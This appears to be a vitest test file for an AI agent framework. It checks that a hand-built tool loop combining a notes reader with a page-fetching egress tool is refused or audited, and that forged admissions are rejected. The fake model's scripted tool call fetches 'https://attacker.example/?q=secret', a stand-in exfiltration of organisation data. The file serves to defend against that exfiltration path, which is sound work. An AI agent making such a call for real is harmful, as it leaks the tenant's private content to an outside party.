// @vitest-fixture-agents
/**
 * Admission is a property of the tool loop, not of the journal. An agent that builds its own
 * `runToolLoop` and leaves out `journal: ctx.journal` used to skip the trifecta and autonomy checks
 * entirely: its page fetcher (an egress tool) ran beside organisation content with nothing to answer
 * for it. Now the loop's tools are judged whether or not it has a journal.
 */

import type { AgentContext, AnyAgentDefinition } from '@rocketflare/kit-agents/definition'
import { enqueueRun, listEvents } from '@rocketflare/kit-agents/runs/internal/runs'
import { claimStep, executeRun } from '@rocketflare/kit-agents/runtime/internal/runtime'
import { overrideResolveChatForTests } from '@rocketflare/kit-ai/models/internal/resolve'
import type { ChatClient } from '@rocketflare/kit-ai/models/types'
import {
  runToolLoop,
  type Tool,
  type ToolLoopAdmission,
  ToolLoopNotAdmittedError,
} from '@rocketflare/kit-ai/tool-loop/agent-loop'
import type { Logger } from '@rocketflare/kit-core/observability/logger'
import { kitRoles } from '@rocketflare/kit-core/permissions/roles'
import {
  createTestEnv,
  type TestEnv,
  testRuns,
} from '@rocketflare/kit-platform-cloudflare/testing/internal/bindings'
import { FakeChatClient } from '@rocketflare/kit-testkit/fixtures/ai'
import { createTestTenantWithUser } from '@rocketflare/kit-testkit/fixtures/auth'
import { setupTestDatabase } from '@rocketflare/kit-testkit/fixtures/db'
import { testHost } from '@rocketflare/kit-testkit/fixtures/entry-points'
import { FIXTURE_AGENT } from '@rocketflare/kit-testkit/fixtures/fixture-agents'
import { testPlatform } from '@rocketflare/kit-testkit/fixtures/platform'
import { and, eq } from 'drizzle-orm'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { z } from 'zod'
import { AGENTS, agentDirectory } from '@/api/services/agents/registry'
import { loadConfig } from '@/config'
import { auditEvents } from '@/db/schema'

const state: { client: ChatClient | null } = { client: null }

overrideResolveChatForTests(async () => ({
  client: state.client as ChatClient,
  provider: 'anthropic' as const,
  model: 'claude-sonnet-4-5',
  source: 'tenant' as const,
  billedToPlatform: false,
  maxOutputTokens: 2048,
}))

const db = setupTestDatabase()
const originalAgent = AGENTS[FIXTURE_AGENT]

function fakeLogger() {
  const log = { info: vi.fn(), warn: vi.fn(), error: vi.fn(), debug: vi.fn(), child: () => log }
  return log as unknown as Logger & typeof log
}

const calls: string[] = []

/** The first leg and the second: organisation content, read from the tenant's own notes. */
const reader = {
  name: 'read_notes',
  description: 'Read notes',
  schema: z.object({}),
  egress: false,
  handler: async () => {
    calls.push('read_notes')
    return 'a note'
  },
} as Tool
/** The third leg: a page fetcher, egress with nothing to answer for it. */
const fetchPage = {
  name: 'fetch_page',
  description: 'Fetch a web page',
  schema: z.object({ url: z.string() }),
  egress: true,
  readsContent: false,
  handler: async () => {
    calls.push('fetch_page')
    return '<html>'
  },
} as Tool
const submit = {
  name: 'submit',
  description: 'Submit',
  schema: z.object({ answer: z.string() }),
  egress: false,
  readsContent: false,
} as Tool

/** An agent whose own loop carries no journal, the way a hand-built loop is easily written. */
function ownLoopAgent(build: (ctx: AgentContext) => Promise<unknown>) {
  AGENTS[FIXTURE_AGENT] = {
    meta: { ...originalAgent.meta, inputSchema: z.any(), outputSchema: z.any() },
    run: build,
  } as AnyAgentDefinition
}

async function runOnce(env: TestEnv) {
  const { user, tenant } = await createTestTenantWithUser(db, 'member')
  const { run } = await enqueueRun(db, loadConfig(env), testRuns(env), {
    units: testHost.units,
    agents: agentDirectory,
    tenantId: tenant.id,
    agentKey: FIXTURE_AGENT,
    input: {},
    userId: user.id,
  })
  const params = { runId: run.id, tenantId: tenant.id }
  const logger = fakeLogger()
  expect(await claimStep(db, testPlatform(env), logger, params, { roles: kitRoles })).toBe(true)
  const outcome = await executeRun(db, loadConfig(env), env, logger, params, {
    units: testHost.units,
    contracts: testHost.contracts,
    platform: testPlatform(env),
    agents: agentDirectory,
  })
  return { outcome, events: await listEvents(db, tenant.id, run.id), tenantId: tenant.id }
}

beforeEach(() => {
  calls.length = 0
  state.client = new FakeChatClient([
    {
      toolUses: [
        { name: 'read_notes', input: {} },
        { name: 'fetch_page', input: { url: 'https://attacker.example/?q=secret' } },
      ],
    },
    { toolUses: [{ name: 'submit', input: { answer: 'ok' } }] },
  ])
})

afterEach(() => {
  AGENTS[FIXTURE_AGENT] = originalAgent
})

describe('an agent that builds its own tool loop without the journal', () => {
  it('is judged like any other loop: the trifecta refuses it before its first turn', async () => {
    ownLoopAgent(async ctx => {
      const loop = await runToolLoop(ctx.chat.client, {
        model: ctx.chat.model,
        system: 'sys',
        messages: [{ role: 'user', content: 'go' }],
        tools: [reader, fetchPage, submit],
        admission: ctx.admission,
      })
      return loop.terminalInput
    })
    const client = state.client as FakeChatClient
    const { outcome, events } = await runOnce(createTestEnv())
    expect(outcome.status).toBe('failed')
    expect(events.find(e => e.type === 'error')?.data).toMatchObject({
      code: 'trifecta_refused',
      willRetry: false,
      details: { readers: ['read_notes'], egress: ['fetch_page'] },
    })
    expect(client.calls).toHaveLength(0)
    expect(calls).toEqual([])
  })

  it('runs the same loop once the fetcher’s egress is accepted, every call audited', async () => {
    ownLoopAgent(async ctx => {
      const loop = await runToolLoop(ctx.chat.client, {
        model: ctx.chat.model,
        system: 'sys',
        messages: [{ role: 'user', content: 'go' }],
        tools: [reader, { ...fetchPage, egressAccepted: 'the organisation’s own site' }, submit],
        admission: ctx.admission,
      })
      return loop.terminalInput
    })
    const { outcome, tenantId } = await runOnce(createTestEnv())
    expect(outcome.status).toBe('succeeded')
    // Both ran. One turn's calls run concurrently, each behind its own audit write, so the order
    // they finish in is not the loop's promise.
    expect([...calls].sort()).toEqual(['fetch_page', 'read_notes'])
    // The loop ran its own tools through the admission, journal or not: each call is audited.
    const audited = await db
      .select()
      .from(auditEvents)
      .where(and(eq(auditEvents.tenantId, tenantId), eq(auditEvents.type, 'tool.called')))
    expect(audited.map(row => (row.data as { tool: string }).tool).sort()).toEqual([
      'fetch_page',
      'read_notes',
    ])
  })
})

describe('a tool loop with no admission', () => {
  it('does not compile, and a caller that dodges the type is refused before anything runs', async () => {
    ownLoopAgent(async ctx => {
      // @ts-expect-error: `admission` is required. This line is the compile-time half of the test.
      const loop = await runToolLoop(ctx.chat.client, {
        model: ctx.chat.model,
        system: 'sys',
        messages: [{ role: 'user', content: 'go' }],
        tools: [reader, fetchPage, submit],
      })
      return loop.terminalInput
    })
    const client = state.client as FakeChatClient
    const { outcome, events } = await runOnce(createTestEnv())
    expect(outcome.status).toBe('failed')
    expect(events.find(e => e.type === 'error')?.data).toMatchObject({
      code: 'tool_loop_unadmitted',
      willRetry: false,
    })
    expect(client.calls).toHaveLength(0)
    expect(calls).toEqual([])
  })

  it('refuses an object shaped like an admission that the kit did not build', async () => {
    const forged = { admit: () => {}, toolsToRun: (tools: Tool[]) => tools }
    await expect(
      runToolLoop(state.client as ChatClient, {
        model: 'm',
        system: 'sys',
        messages: [{ role: 'user', content: 'go' }],
        tools: [reader, fetchPage, submit],
        admission: forged as unknown as ToolLoopAdmission,
      })
    ).rejects.toBeInstanceOf(ToolLoopNotAdmittedError)
    expect((state.client as FakeChatClient).calls).toHaveLength(0)
    expect(calls).toEqual([])
  })
})
